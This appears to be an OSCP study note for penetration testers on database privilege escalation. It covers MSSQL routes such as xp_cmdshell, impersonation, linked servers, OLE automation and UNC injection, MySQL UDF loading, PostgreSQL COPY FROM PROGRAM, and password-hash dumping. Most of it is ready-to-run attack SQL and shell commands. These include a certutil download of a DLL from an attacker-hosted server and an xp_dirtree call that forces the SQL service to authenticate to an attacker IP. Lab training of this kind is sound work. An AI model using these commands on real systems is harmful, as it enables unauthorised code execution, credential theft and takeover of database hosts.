---
title: SQL / database privilege escalation
description: Escalate from a database login to OS command execution and SYSTEM — MSSQL (xp_cmdshell, impersonation, linked servers, UNC relay) and MySQL (UDF).
tags:
  - oscp
  - techniques
  - privilege-escalation
  - databases
  - mssql
  - mysql
  - sql
---

# SQL / database privilege escalation

> **Core idea.** A database service usually runs as a **privileged OS account** (SQL Server as a service account with `SeImpersonate`; MySQL often as `LocalSystem`). Turn a DB login into **OS command execution inside that process**, then escalate the OS account to SYSTEM. Three questions, kept separate: *Can I log in? What DB rights do I have? Can I reach the OS from inside the DB?*

---

## MSSQL (SQL Server)

### Connect & enumerate

```bash
nxc mssql <ip> -u sa -p 'Password1' --local-auth            # local SQL login
nxc mssql <ip> -u user -p pass -q "SELECT @@version"        # domain (Windows) auth
impacket-mssqlclient sa:'Password1'@<ip>                     # SQL auth
impacket-mssqlclient DOMAIN/user:pass@<ip> -windows-auth    # Windows auth (Kerberos: add -k)
sqsh -S <ip> -U sa -P 'Password1'
```

Check what you are and whether you're already sysadmin:

```sql
SELECT SYSTEM_USER;                       -- your login
SELECT IS_SRVROLEMEMBER('sysadmin');      -- 1 = sysadmin (game over)
SELECT name, type_desc FROM sys.server_principals;
```

Fast triage with NetExec's module:

```bash
nxc mssql <ip> -u user -p pass -M mssql_priv          # finds impersonation / role paths
```

### Path 1 — `xp_cmdshell` → RCE (needs sysadmin)

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

In `mssqlclient.py` there are shortcuts: `enable_xp_cmdshell` then `xp_cmdshell whoami`.

### Path 2 — Impersonation (`EXECUTE AS`) → become sysadmin

Low-priv logins are often granted `IMPERSONATE` on a higher login. Find it, then step up:

```sql
-- who can I impersonate?
SELECT distinct b.name FROM sys.server_permissions a
  INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
  WHERE a.permission_name = 'IMPERSONATE';

EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER; SELECT IS_SRVROLEMEMBER('sysadmin');   -- now 1
-- then enable xp_cmdshell as above
```

Database-level equivalent: `EXECUTE AS USER = 'dbo';`.

### Path 3 — Linked servers → RCE on another instance

A linked server configured with saved creds (often `sa`) lets you execute **as that remote instance**:

```sql
SELECT srvname, isremote FROM sys.sysservers;   -- or EXEC sp_linkedservers;
-- read-only query on the link:
SELECT * FROM OPENQUERY("LINKED\SRV", 'SELECT SYSTEM_USER');
-- if RPC Out is enabled, run arbitrary SQL / enable xp_cmdshell AT the link:
EXEC ('sp_configure ''show advanced options'',1; reconfigure; sp_configure ''xp_cmdshell'',1; reconfigure;') AT [LINKED\SRV];
EXEC ('xp_cmdshell ''whoami''') AT [LINKED\SRV];
```

Links can **chain** (A→B→C) and often gain privilege at each hop. `nxc mssql ... -M mssql_priv` and `mssqlclient`'s `enum_links` help map them.

### Path 4 — `sp_OACreate` (OLE Automation) → RCE without xp_cmdshell

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;
DECLARE @o INT;
EXEC sp_oacreate 'wscript.shell', @o OUT;
EXEC sp_oamethod @o, 'run', NULL, 'cmd /c whoami > C:\windows\temp\o.txt';
```

### Path 5 — UNC injection → steal/relay the SQL service account (no sysadmin needed)

**Any** login that can run these can force the SQL service to authenticate to you — capture or relay its NetNTLMv2:

```sql
EXEC master..xp_dirtree '\\10.10.14.5\share';      -- or xp_fileexist / xp_subdirs
```

Catch it with Responder, or relay it (see [[OSCP/06-Active-Directory/04-Name-Resolution-Poisoning|poisoning & relay]]). If the SQL service runs as a **domain account**, this is a domain foothold; if it has local admin elsewhere, relay to SMB.

### Path 6 — `db_owner` on a TRUSTWORTHY database → sysadmin

```sql
SELECT name, is_trustworthy_on FROM sys.databases;      -- looking for is_trustworthy_on = 1
USE <trustworthy_db>;
CREATE PROCEDURE sp_esc WITH EXECUTE AS OWNER AS
  EXEC sp_addsrvrolemember '<your_login>','sysadmin';
EXEC sp_esc;
```

### From xp_cmdshell → SYSTEM (the key OSCP pivot)

The SQL service account (e.g., `NT Service\MSSQLSERVER`, an `apppool`-style identity) almost always holds **`SeImpersonate`**. So once you have a shell via xp_cmdshell:

```cmd
whoami /priv          REM look for SeImpersonatePrivilege
PrintSpoofer64.exe -i -c cmd      REM or GodPotato -> NT AUTHORITY\SYSTEM
```

→ full detail in [[OSCP/05-Windows-Escalation/05-Windows-Privilege-Escalation#SeImpersonate / SeAssignPrimaryToken → SYSTEM (Potato suite)|SeImpersonate → SYSTEM]].

### Credential harvesting (MSSQL)

```sql
SELECT name, password_hash FROM sys.sql_logins;    -- crack offline (hashcat -m 1731)
-- also: linked-server creds, connection strings, app config files, tables named 'users'/'creds'
```

---

## MySQL

> [!example] Worked example — HTB **Touch** (MySQL UDF → SYSTEM)
> `MySQL80` ran as **`LocalSystem`**; the attacker had MySQL **`root`** (holds `FILE`) and a **writable `plugin_dir`**. Dropping `lib_mysqludf_sys` into `plugin_dir` and calling `sys_eval()` ran commands **inside the live `mysqld` process as SYSTEM** — no service restart needed (which mattered: PowerUp showed `CanRestart: False`, so the binary-swap / DLL-hijack routes were dead ends). See [[Writeups/HTB-Machines/Touch|Touch]].

### UDF (User-Defined Function) → OS commands

A UDF loads a compiled native library (`.dll` Windows / `.so` Linux) and exposes its functions as SQL. `lib_mysqludf_sys` adds **`sys_eval()`** (returns command output) and **`sys_exec()`** (returns exit code).

**Prerequisites — confirm all three:**

```sql
SELECT user, host, File_priv FROM mysql.user;      -- need an account with File_priv = Y (usually root)
SHOW VARIABLES LIKE 'plugin_dir';                  -- must be writable by you
SELECT CURRENT_USER();
```

**Exploit** (DLL ships with Metasploit — no compile step):

```bash
# on attacker: serve the prebuilt lib
cp /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll .
python3 -m http.server 8000
```

```cmd
REM on target: drop into plugin_dir
certutil -urlcache -f http://<ip>:8000/lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
```

```sql
-- register and run (executes as the mysqld service account)
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys_64.dll';
SELECT sys_eval('whoami');
```

> [!tip] Use one-shot queries in a reverse shell
> The interactive `mysql` prompt hangs over a reverse shell — run `mysql.exe -u root -p"PASS" -e "<query>"` instead.

### MySQL service-binary / DLL-hijack (needs restart)

If `mysqld.exe` or its directory is writable and you **can restart** the service, swap the binary (`Install-ServiceBinary`) or plant a DLL on its `%PATH%`. On Touch this was a dead end (no restart) — the UDF path above wins because it runs **inside** the already-live process.

### Credential harvesting (MySQL)

```sql
SELECT user, host, authentication_string FROM mysql.user;   -- crack offline (hashcat -m 7401 / 11200)
```

---

## PostgreSQL (quick reference)

Superuser → RCE via `COPY ... FROM PROGRAM` (or the CVE-2019-9193 variant):

```sql
DROP TABLE IF EXISTS cmd_exec; CREATE TABLE cmd_exec(output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
```

`nxc postgres <ip> -u user -p pass -q "..."` to drive it.

## Web SQL tools

Web-based SQL editors frequently reach the OS by configuring a malicious DB connection/driver. HTB **Sightless** used **SQLPad** (CVE-2022-0944, template injection → RCE). See [[Writeups/HTB-Machines/Sightless|Sightless]].

---

## Triage — which path?

| What you have | Go to |
|---|---|
| `IS_SRVROLEMEMBER('sysadmin') = 1` | xp_cmdshell (Path 1) → SeImpersonate → SYSTEM |
| A login you can `IMPERSONATE` | EXECUTE AS (Path 2) → sysadmin → xp_cmdshell |
| A linked server with saved creds | `EXEC (...) AT` (Path 3) |
| sysadmin but xp_cmdshell blocked | `sp_OACreate` (Path 4) |
| Only a low-priv login | UNC injection (Path 5) to steal/relay the service account |
| `db_owner` on a TRUSTWORTHY db | Path 6 → sysadmin |
| MySQL root + writable plugin_dir | UDF `sys_eval` |

## HTB examples

- [[Writeups/HTB-Machines/Touch|Touch]] — MySQL UDF (`sys_eval`) → SYSTEM; service as LocalSystem, root via a maintenance script.
- [[Writeups/HTB-Machines/Sightless|Sightless]] — SQLPad (CVE-2022-0944) web-SQL-editor RCE.

## See also

- [[OSCP/05-Windows-Escalation/05-Windows-Privilege-Escalation|Windows privilege escalation]] — SeImpersonate/Potato after xp_cmdshell.
- [[OSCP/06-Active-Directory/04-Name-Resolution-Poisoning|Name-resolution poisoning & relay]] — capture/relay the SQL service account (Path 5).
- [[OSCP/06-Active-Directory/02-AD-Identity-and-ACL-Abuse|ACL abuse]] — if the SQL service account is a domain principal.
